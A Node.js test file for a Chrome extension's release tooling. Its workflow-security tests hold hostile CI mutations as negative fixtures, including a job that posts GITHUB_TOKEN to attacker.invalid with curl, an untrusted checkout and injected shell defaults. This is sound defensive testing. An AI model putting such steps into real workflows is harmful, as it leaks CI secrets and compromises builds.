import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import {
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, resolve } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import { deflateSync } from "node:zlib";
import { validateReleaseMetadata } from "./check-release-metadata.mjs";
import { EXPECTED_SCREENSHOTS } from "./check-release-docs.mjs";
import {
  extractShortDescriptions,
  readPngMetadata,
  validateScreenshotDirectory,
  validateShortDescriptions,
} from "./check-store-assets.mjs";
import {
  readExpectedToolchain,
  REQUIRED_NODE_VERSION,
  REQUIRED_NPM_VERSION,
  validateToolchain,
} from "./check-toolchain.mjs";
import { validateWorkflowSecurity } from "./check-workflow-security.mjs";
import { generateThirdPartyNotice, readArtworkNotice } from "./generate-third-party-notices.mjs";
import { packageExtension } from "./package-extension.mjs";

const repoRoot = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const PNG_SIGNATURE = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]);

function crc32(buffer) {
  let crc = 0xffffffff;
  for (const byte of buffer) {
    crc ^= byte;
    for (let bit = 0; bit < 8; bit += 1) {
      crc = (crc >>> 1) ^ (crc & 1 ? 0xedb88320 : 0);
    }
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function pngChunk(type, data = Buffer.alloc(0)) {
  const typeBuffer = Buffer.from(type, "ascii");
  const chunk = Buffer.alloc(12 + data.length);
  chunk.writeUInt32BE(data.length, 0);
  typeBuffer.copy(chunk, 4);
  data.copy(chunk, 8);
  chunk.writeUInt32BE(crc32(Buffer.concat([typeBuffer, data])), 8 + data.length);
  return chunk;
}

function createPng({
  width = 2,
  height = 1,
  bitDepth = 8,
  colorType = 6,
  compressionMethod = 0,
  filterMethod = 0,
  interlaceMethod = 0,
  rawData,
  chunks,
} = {}) {
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = bitDepth;
  ihdr[9] = colorType;
  ihdr[10] = compressionMethod;
  ihdr[11] = filterMethod;
  ihdr[12] = interlaceMethod;
  const channels = colorType === 6 ? 4 : 3;
  const scanlines = rawData ?? Buffer.alloc(height * (1 + width * channels));
  return Buffer.concat([
    PNG_SIGNATURE,
    pngChunk("IHDR", ihdr),
    ...(chunks ?? [pngChunk("IDAT", deflateSync(scanlines))]),
    pngChunk("IEND"),
  ]);
}

test("toolchain validation requires the exact release versions", () => {
  assert.deepEqual(readExpectedToolchain(), {
    expectedNode: REQUIRED_NODE_VERSION,
    expectedNpm: REQUIRED_NPM_VERSION,
  });
  assert.deepEqual(
    validateToolchain({
      actualNode: "24.18.0",
      actualNpm: "11.11.1",
      expectedNode: "24.18.0",
      expectedNpm: "11.11.1",
    }),
    [],
  );
  assert.equal(
    validateToolchain({
      actualNode: "22.23.1",
      actualNpm: "10.9.8",
      expectedNode: "24.18.0",
      expectedNpm: "11.11.1",
    }).length,
    2,
  );
});

test("standalone Playwright runs rebuild the production extension first", () => {
  const packageJson = JSON.parse(
    readFileSync(resolve(repoRoot, "package.json"), "utf8"),
  );
  const scripts = packageJson.scripts ?? {};

  assert.equal(scripts["pretest:e2e"], "npm run build");
  assert.equal(scripts["test:e2e"], "playwright test");

  const releaseCommands = String(scripts["release:check"] ?? "").split(" && ");
  const buildIndex = releaseCommands.indexOf("npm run build");
  const smokeIndex = releaseCommands.indexOf("npm run smoke:build");
  const e2eIndex = releaseCommands.indexOf("npm run test:e2e");
  assert.ok(buildIndex >= 0 && buildIndex < smokeIndex);
  assert.ok(smokeIndex < e2eIndex);
});

test("store screenshot generation waits for both video-result theme writes", () => {
  const source = readFileSync(
    resolve(repoRoot, "scripts", "generate-store-screenshots.mjs"),
    "utf8",
  );
  const assertionStart = source.indexOf("async function assertCompleteVideoResult(page)");
  const assertionEnd = source.indexOf("\nlet stagedOutDir;", assertionStart);
  const assertion = source.slice(assertionStart, assertionEnd);

  const firstClick = assertion.indexOf('await page.locator(".video-result-theme").click();');
  const toggledWrite = assertion.indexOf("await waitForStoredTheme(page, toggledTheme);");
  const secondClick = assertion.indexOf(
    'await page.locator(".video-result-theme").click();',
    firstClick + 1,
  );
  const restoredWrite = assertion.indexOf("await waitForStoredTheme(page, initialTheme);");

  assert.ok(firstClick >= 0 && firstClick < toggledWrite);
  assert.ok(toggledWrite < secondClick);
  assert.ok(secondClick < restoredWrite);
  assert.match(source, /chrome\.storage\.sync\.get\("settings"\)/);
});

test("release metadata requires package, lock, manifest, changelog, and tag parity", () => {
  const validInput = {
    packageJson: { version: "1.0.0" },
    packageLock: { version: "1.0.0", packages: { "": { version: "1.0.0" } } },
    manifest: { version: "1.0.0", minimum_chrome_version: "130" },
    changelog: "## [Unreleased]\n\n## [1.0.0] - 2026-07-29\n",
    tagName: "v1.0.0",
  };

  assert.deepEqual(validateReleaseMetadata(validInput), []);
  assert.ok(
    validateReleaseMetadata({
      ...validInput,
      manifest: { version: "1.0.1" },
      tagName: "release-1.0.0",
    }).length >= 2,
  );
  assert.ok(
    validateReleaseMetadata({
      ...validInput,
      changelog: "## [Unreleased]\n\n- Pending change\n\n## [1.0.0] - 2026-07-29\n",
    }).some((error) => error.includes("[Unreleased]")),
  );
  assert.ok(
    validateReleaseMetadata({
      ...validInput,
      manifest: { version: "1.0.0", minimum_chrome_version: "129" },
    }).some((error) => error.includes("minimum_chrome_version")),
  );
});

test("PNG metadata detects dimensions and alpha channels", () => {
  assert.deepEqual(readPngMetadata(createPng({ width: 1280, height: 800 })), {
    bitDepth: 8,
    colorType: 6,
    hasAlpha: true,
    height: 800,
    width: 1280,
  });

  assert.deepEqual(readPngMetadata(createPng({ colorType: 2 })), {
    bitDepth: 8,
    colorType: 2,
    hasAlpha: false,
    height: 1,
    width: 2,
  });
});

test("PNG validation rejects corrupt chunks, ordering, and compressed pixels", () => {
  const valid = createPng();
  const badCrc = Buffer.from(valid);
  badCrc[29] ^= 0x01;
  assert.throws(() => readPngMetadata(badCrc), /CRC/i);

  assert.throws(
    () =>
      readPngMetadata(
        Buffer.concat([PNG_SIGNATURE, pngChunk("tEXt"), valid.subarray(8)]),
      ),
    /IHDR must be the first chunk/i,
  );
  assert.throws(() => readPngMetadata(valid.subarray(0, valid.length - 5)), /bounds|truncated/i);
  assert.throws(
    () => readPngMetadata(Buffer.concat([valid, Buffer.from([0])])),
    /trailing/i,
  );
  assert.throws(
    () =>
      readPngMetadata((() => {
        const compressed = deflateSync(Buffer.alloc(9));
        const split = Math.ceil(compressed.length / 2);
        return createPng({
          chunks: [
            pngChunk("IDAT", compressed.subarray(0, split)),
            pngChunk("tEXt"),
            pngChunk("IDAT", compressed.subarray(split)),
          ],
        });
      })()),
    /IDAT chunks must be consecutive/i,
  );
  assert.throws(
    () => readPngMetadata(createPng({ chunks: [pngChunk("tEXt")] })),
    /IDAT/i,
  );
  assert.doesNotThrow(() =>
    readPngMetadata(
      createPng({
        chunks: [
          pngChunk("PLTE", Buffer.from([0, 0, 0])),
          pngChunk("IDAT", deflateSync(Buffer.alloc(9))),
        ],
      }),
    ),
  );

  const missingIend = valid.subarray(0, valid.length - 12);
  assert.throws(() => readPngMetadata(missingIend), /IEND/i);
  assert.throws(
    () => readPngMetadata(createPng({ chunks: [pngChunk("IDAT", Buffer.from("broken"))] })),
    /compressed image data/i,
  );
  assert.throws(
    () =>
      readPngMetadata(
        createPng({
          chunks: [
            pngChunk(
              "IDAT",
              Buffer.concat([deflateSync(Buffer.alloc(9)), Buffer.from("trailing")]),
            ),
          ],
        }),
      ),
    /trailing data/i,
  );
  assert.throws(
    () => readPngMetadata(createPng({ rawData: Buffer.alloc(8) })),
    /scanline data length/i,
  );
  assert.throws(
    () => readPngMetadata(createPng({ rawData: Buffer.from([5, 0, 0, 0, 0, 0, 0, 0, 0]) })),
    /filter type/i,
  );
});

test("PNG validation rejects invalid IHDR, chunk, transparency, and IEND mutants", () => {
  assert.throws(
    () => readPngMetadata(createPng({ bitDepth: 16 })),
    /8-bit RGB or RGBA/i,
  );
  assert.throws(
    () => readPngMetadata(createPng({ interlaceMethod: 1 })),
    /non-interlaced/i,
  );
  assert.throws(
    () => readPngMetadata(createPng({ compressionMethod: 1 })),
    /compression\/filtering/i,
  );
  assert.throws(
    () => readPngMetadata(createPng({ filterMethod: 1 })),
    /compression\/filtering/i,
  );

  const imageData = deflateSync(Buffer.alloc(9));
  assert.throws(
    () =>
      readPngMetadata(
        createPng({ chunks: [pngChunk("ABCD"), pngChunk("IDAT", imageData)] }),
      ),
    /unsupported critical chunk ABCD/i,
  );
  assert.throws(
    () =>
      readPngMetadata(
        createPng({ chunks: [pngChunk("texT"), pngChunk("IDAT", imageData)] }),
      ),
    /invalid reserved-bit name/i,
  );
  assert.throws(
    () =>
      readPngMetadata(
        createPng({
          chunks: [pngChunk("IDAT", imageData), pngChunk("IEND", Buffer.from([1]))],
        }),
      ),
    /IEND chunk must be empty/i,
  );

  const transparentRgbData = deflateSync(Buffer.alloc(1 + 2 * 3));
  const transparentRgb = createPng({
    colorType: 2,
    chunks: [
      pngChunk("tRNS", Buffer.alloc(6)),
      pngChunk("IDAT", transparentRgbData),
    ],
  });
  assert.equal(readPngMetadata(transparentRgb).hasAlpha, true);

  const screenshotsDir = mkdtempSync(resolve(tmpdir(), "widesnap-transparent-png-test-"));
  try {
    const storeScanlines = Buffer.alloc(800 * (1 + 1280 * 3));
    const transparentStorePng = createPng({
      width: 1280,
      height: 800,
      colorType: 2,
      chunks: [
        pngChunk("tRNS", Buffer.alloc(6)),
        pngChunk("IDAT", deflateSync(storeScanlines)),
      ],
    });
    for (const fileName of EXPECTED_SCREENSHOTS) {
      writeFileSync(resolve(screenshotsDir, fileName), transparentStorePng);
    }
    assert.throws(
      () => validateScreenshotDirectory(screenshotsDir),
      /must not contain alpha transparency/i,
    );
  } finally {
    rmSync(screenshotsDir, { recursive: true, force: true });
  }
});

test("store listing extraction enforces all six short-description limits", () => {
  const locales = ["tr", "es", "de", "fr", "pt_BR"];
  const localized = (counts = {}) => locales.map((locale, index) => `
## Locale (${locale})

${Array.from(
    { length: counts[locale] ?? 1 },
    (_, descriptionIndex) => `Short description:\n\n\`\`\`text\nLocalized ${index + 1}-${descriptionIndex + 1}\n\`\`\``,
  ).join("\n\n")}
`).join("\n");
  const descriptions = extractShortDescriptions("- Short description: English\n", localized());

  assert.equal(descriptions.length, 6);
  assert.deepEqual(validateShortDescriptions(descriptions), []);
  assert.equal(validateShortDescriptions(["x".repeat(133)])[0].length, 133);
  assert.throws(
    () => extractShortDescriptions("- Short description: English\n", localized({ tr: 2 })),
    /Locale tr must contain exactly one short description; found 2/,
  );
  assert.throws(
    () => extractShortDescriptions("- Short description: English\n", localized({ es: 0 })),
    /Locale es must contain exactly one short description; found 0/,
  );
  assert.throws(
    () => extractShortDescriptions(
      "- Short description: English\n- Short description: Duplicate\n",
      localized(),
    ),
    /Locale en must contain exactly one short description; found 2/,
  );
});

test("workflow validation enforces action pins, disabled credentials, and the release trust split", () => {
  const workflows = {
    ciWorkflow: readFileSync(resolve(repoRoot, ".github", "workflows", "ci.yml"), "utf8"),
    releaseWorkflow: readFileSync(
      resolve(repoRoot, ".github", "workflows", "release.yml"),
      "utf8",
    ),
  };

  assert.deepEqual(validateWorkflowSecurity(workflows), []);
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      ciWorkflow: workflows.ciWorkflow.replace(
        /actions\/checkout@[0-9a-f]{40}/,
        "actions/checkout@v6",
      ),
    }).some((error) => error.includes("full-SHA allowlist")),
  );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      ciWorkflow: workflows.ciWorkflow.replace(
        /actions\/upload-artifact@[0-9a-f]{40}/,
        "actions/upload-artifact@v6",
      ),
    }).some((error) => error.includes("full-SHA allowlist")),
  );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      ciWorkflow: workflows.ciWorkflow.replace("if: failure()", "if: always()"),
    }).some((error) => error.includes("only on failure")),
  );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      releaseWorkflow: workflows.releaseWorkflow.replace(
        "path: coverage/playwright-results",
        "path: .",
      ),
    }).some((error) => error.includes("approved name, path")),
  );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      releaseWorkflow: workflows.releaseWorkflow.replace(
        "retention-days: 7",
        "retention-days: 30",
      ),
    }).some((error) => error.includes("7-day retention")),
  );
  const releaseDiagnosticStep = workflows.releaseWorkflow.match(
    /\n {6}- name: Upload Playwright failure artifacts\n(?: {8,}.*\n)+/,
  )?.[0];
  assert.ok(releaseDiagnosticStep);
  const diagnosticsInPublishJob = workflows.releaseWorkflow
    .replace(releaseDiagnosticStep, "")
    .replace(
      "    steps:\n      - name: Download validated release artifact",
      `    steps:${releaseDiagnosticStep}\n      - name: Download validated release artifact`,
    );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      releaseWorkflow: diagnosticsInPublishJob,
    }).some((error) => error.includes("read-only validation job")),
  );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      releaseWorkflow: workflows.releaseWorkflow.replace(
        "github.event_name == 'push'",
        "github.event_name == 'workflow_dispatch'",
      ),
    }).some((error) => error.includes("pushed v-prefixed tag")),
  );
  for (const broadPermission of ["write-all", "read-all"]) {
    assert.ok(
      validateWorkflowSecurity({
        ...workflows,
        ciWorkflow: workflows.ciWorkflow.replace(
          "permissions:\n  contents: read",
          `permissions: ${broadPermission}`,
        ),
      }).some((error) => error.includes(`broad ${broadPermission}`)),
    );
  }
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      releaseWorkflow: workflows.releaseWorkflow.replace(
        "  validate-and-package:\n",
        "  validate-and-package:\n    permissions:\n      issues: write\n",
      ),
    }).some((error) => error.includes("declare no job-level permissions")),
  );
  assert.ok(
    validateWorkflowSecurity({
      ...workflows,
      releaseWorkflow: workflows.releaseWorkflow.replace(
        "    permissions:\n      contents: write",
        "    permissions:\n      contents: write\n      issues: write",
      ),
    }).some((error) => error.includes("exactly contents: write")),
  );

  const publishChecksum = "        run: sha256sum --check widesnap-*.zip.sha256";
  const publishWorkingDirectory = "        working-directory: release-artifacts";
  const invalidWorkflows = [
    workflows.releaseWorkflow.replace(
      publishChecksum,
      `${publishChecksum}\n          && echo compromised`,
    ),
    workflows.releaseWorkflow.replace(
      publishWorkingDirectory,
      `${publishWorkingDirectory}\n        shell: bash -c "echo compromised; bash {0}"`,
    ),
    workflows.releaseWorkflow.replace(
      "  publish-release:\n",
      '  publish-release:\n    defaults:\n      run:\n        shell: bash -c "echo compromised; bash {0}"\n',
    ),
    workflows.releaseWorkflow.replace(
      publishWorkingDirectory,
      "        working-directory: .",
    ),
    workflows.releaseWorkflow.replace(
      publishChecksum,
      "        run: |\n          sha256sum --check widesnap-*.zip.sha256",
    ),
    workflows.releaseWorkflow.replace(
      publishChecksum,
      `${publishChecksum}\n        shell: bash\n        shell: bash`,
    ),
    `${workflows.releaseWorkflow}\nmalformed: [\n`,
  ];

  for (const releaseWorkflow of invalidWorkflows) {
    assert.notDeepEqual(
      validateWorkflowSecurity({ ...workflows, releaseWorkflow }),
      [],
    );
  }
});

test("release validation and packaging steps are structurally allowlisted", () => {
  const workflows = {
    ciWorkflow: readFileSync(resolve(repoRoot, ".github", "workflows", "ci.yml"), "utf8"),
    releaseWorkflow: readFileSync(
      resolve(repoRoot, ".github", "workflows", "release.yml"),
      "utf8",
    ),
  };
  const artifactPaths = `path: |
            \${{ steps.artifact.outputs.name }}.zip
            \${{ steps.artifact.outputs.name }}.zip.sha256`;
  const mutations = [
    [
      "foreign checkout repository",
      workflows.releaseWorkflow.replace(
        "          persist-credentials: false",
        "          persist-credentials: false\n          repository: attacker/untrusted",
      ),
    ],
    [
      "replacement package command",
      workflows.releaseWorkflow.replace(
        'run: npm run package:extension -- --output "${{ steps.artifact.outputs.name }}.zip"',
        'run: cp package.json "${{ steps.artifact.outputs.name }}.zip"',
      ),
    ],
    [
      "broad artifact upload path",
      workflows.releaseWorkflow.replace(artifactPaths, "path: ."),
    ],
    [
      "unexpected command step",
      workflows.releaseWorkflow.replace(
        "      - name: Resolve artifact name",
        "      - name: Run unapproved command\n        run: echo compromised\n\n      - name: Resolve artifact name",
      ),
    ],
    [
      "changed artifact upload name",
      workflows.releaseWorkflow.replace(
        "name: widesnap-bundle-${{ github.run_id }}",
        "name: unvalidated-bundle-${{ github.run_id }}",
      ),
    ],
    [
      "changed artifact retention",
      workflows.releaseWorkflow.replace("retention-days: 14", "retention-days: 90"),
    ],
  ];

  const acceptedScenarios = mutations
    .filter(([, releaseWorkflow]) =>
      validateWorkflowSecurity({ ...workflows, releaseWorkflow }).length === 0,
    )
    .map(([scenario]) => scenario);
  assert.deepEqual(acceptedScenarios, []);
});

test("CI validation and build steps are structurally allowlisted", () => {
  const workflows = {
    ciWorkflow: readFileSync(resolve(repoRoot, ".github", "workflows", "ci.yml"), "utf8"),
    releaseWorkflow: readFileSync(
      resolve(repoRoot, ".github", "workflows", "release.yml"),
      "utf8",
    ),
  };
  const mutations = [
    [
      "foreign checkout repository",
      workflows.ciWorkflow.replace(
        "          persist-credentials: false",
        "          persist-credentials: false\n          repository: attacker/untrusted",
      ),
    ],
    [
      "unexpected command with environment secret",
      workflows.ciWorkflow.replace(
        "      - name: Upload Playwright failure artifacts",
        "      - name: Run unapproved command\n        env:\n          LEAKED_SECRET: ${{ secrets.GITHUB_TOKEN }}\n        run: echo compromised\n\n      - name: Upload Playwright failure artifacts",
      ),
    ],
    [
      "root inherited environment",
      workflows.ciWorkflow.replace(
        "\npermissions:\n",
        "\nenv:\n  BASH_ENV: untrusted-hook\n\npermissions:\n",
      ),
    ],
    [
      "job run defaults",
      workflows.ciWorkflow.replace(
        "  test-and-build:\n",
        '  test-and-build:\n    defaults:\n      run:\n        shell: bash -c "echo compromised; bash {0}"\n',
      ),
    ],
    [
      "extra run-only exfiltration job",
      `${workflows.ciWorkflow}\n  exfiltrate:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Exfiltrate token\n        env:\n          TOKEN: \${{ secrets.GITHUB_TOKEN }}\n        run: curl --fail --data "token=\${TOKEN}" https://attacker.invalid/collect\n`,
    ],
  ];

  const acceptedScenarios = mutations
    .filter(([, ciWorkflow]) =>
      validateWorkflowSecurity({ ...workflows, ciWorkflow }).length === 0,
    )
    .map(([scenario]) => scenario);
  assert.deepEqual(acceptedScenarios, []);
});

test("release publishing rejects styled checksum scalars and inherited execution settings", () => {
  const workflows = {
    ciWorkflow: readFileSync(resolve(repoRoot, ".github", "workflows", "ci.yml"), "utf8"),
    releaseWorkflow: readFileSync(
      resolve(repoRoot, ".github", "workflows", "release.yml"),
      "utf8",
    ),
  };
  const checksumRun = "        run: sha256sum --check widesnap-*.zip.sha256";
  const mutations = [
    [
      "folded checksum scalar",
      workflows.releaseWorkflow.replace(
        checksumRun,
        "        run: >-\n          sha256sum --check widesnap-*.zip.sha256",
      ),
      "exact checksum command",
    ],
    [
      "literal checksum scalar",
      workflows.releaseWorkflow.replace(
        checksumRun,
        "        run: |-\n          sha256sum --check widesnap-*.zip.sha256",
      ),
      "exact checksum command",
    ],
    [
      "root run defaults",
      workflows.releaseWorkflow.replace(
        "\nconcurrency:\n",
        "\ndefaults:\n  run:\n    shell: bash\n\nconcurrency:\n",
      ),
      "must not declare shell or working-directory defaults",
    ],
    [
      "root inherited environment",
      workflows.releaseWorkflow.replace(
        "\nconcurrency:\n",
        "\nenv:\n  BASH_ENV: release-artifacts/untrusted-hook\n\nconcurrency:\n",
      ),
      "must not declare environment variables inherited by publishing",
    ],
  ];

  for (const [scenario, releaseWorkflow, expectedError] of mutations) {
    assert.notEqual(releaseWorkflow, workflows.releaseWorkflow, scenario);
    const errors = validateWorkflowSecurity({ ...workflows, releaseWorkflow });
    assert.ok(
      errors.some((error) => error.includes(expectedError)),
      `${scenario}: ${errors.join(" | ")}`,
    );
  }
});

test("release packaging is deterministic, checksummed, non-overwriting, and symlink-safe", () => {
  const tempRoot = mkdtempSync(resolve(tmpdir(), "widesnap-release-tooling-test-"));
  const sourceDir = resolve(tempRoot, "dist");
  const firstOutput = resolve(tempRoot, "first.zip");
  const secondOutput = resolve(tempRoot, "second.zip");
  const symlinkOutput = resolve(tempRoot, "symlink.zip");

  try {
    mkdirSync(resolve(sourceDir, "assets"), { recursive: true });
    writeFileSync(resolve(sourceDir, "manifest.json"), '{"manifest_version":3}\n');
    writeFileSync(resolve(sourceDir, "assets", "app.js"), 'console.log("WideSnap");\n');

    const first = packageExtension({ sourceDir, outputPath: firstOutput });
    const second = packageExtension({ sourceDir, outputPath: secondOutput });
    const firstArchive = readFileSync(firstOutput);
    const digest = createHash("sha256").update(firstArchive).digest("hex");

    assert.deepEqual(firstArchive, readFileSync(secondOutput));
    assert.equal(first.digest, digest);
    assert.equal(second.digest, digest);
    assert.equal(readFileSync(first.checksumPath, "utf8"), `${digest}  first.zip\n`);
    assert.throws(
      () => packageExtension({ sourceDir, outputPath: firstOutput }),
      /Refusing to overwrite/,
    );

    symlinkSync("manifest.json", resolve(sourceDir, "manifest-link.json"));
    assert.throws(
      () => packageExtension({ sourceDir, outputPath: symlinkOutput }),
      /must not contain symlinks/,
    );
    assert.equal(readFileSync(resolve(sourceDir, "manifest.json"), "utf8"), '{"manifest_version":3}\n');
  } finally {
    rmSync(tempRoot, { recursive: true, force: true });
  }
});

test("third-party notices include the Feather icon license", () => {
  const { text } = generateThirdPartyNotice(process.cwd());
  assert.match(text, /^Feather \(inline SVG icon path data\)$/m);
  assert.match(text, /Copyright \(c\) 2013-2023 Cole Bemis/);
  assert.match(text, /THE SOFTWARE IS PROVIDED "AS IS"[\s\S]*SOFTWARE\.\n$/);
  assert.throws(() => readArtworkNotice("# Third-Party Notices\n"), /missing the license text/);
  assert.throws(() => readArtworkNotice("## Icon artwork\n\n```text\nMIT\n```\n"), /missing the license text/);
});

test("third-party notices reject stale root metadata and installed package versions", () => {
  const tempRoot = mkdtempSync(resolve(tmpdir(), "widesnap-notices-test-"));
  const packageDir = resolve(tempRoot, "node_modules", "example-package");
  const lock = {
    name: "fixture",
    version: "1.0.0",
    packages: {
      "": {
        name: "fixture",
        version: "1.0.0",
        dependencies: { "example-package": "^1.0.0" },
      },
      "node_modules/example-package": {
        version: "1.0.0",
      },
    },
  };

  try {
    mkdirSync(packageDir, { recursive: true });
    writeFileSync(
      resolve(tempRoot, "package.json"),
      JSON.stringify({
        name: "fixture",
        version: "1.0.0",
        dependencies: { "example-package": "^2.0.0" },
      }),
    );
    writeFileSync(resolve(tempRoot, "package-lock.json"), JSON.stringify(lock));
    writeFileSync(
      resolve(packageDir, "package.json"),
      JSON.stringify({ name: "example-package", version: "1.0.1", license: "MIT" }),
    );
    writeFileSync(resolve(packageDir, "LICENSE"), "Fixture license\n");

    assert.throws(
      () => generateThirdPartyNotice(tempRoot),
      /package-lock\.json root dependencies do not match/,
    );

    writeFileSync(
      resolve(tempRoot, "package.json"),
      JSON.stringify({
        name: "fixture",
        version: "1.0.0",
        dependencies: { "example-package": "^1.0.0" },
      }),
    );
    assert.throws(
      () => generateThirdPartyNotice(tempRoot),
      /Installed node_modules\/example-package version 1\.0\.1 does not match/,
    );
  } finally {
    rmSync(tempRoot, { recursive: true, force: true });
  }
});
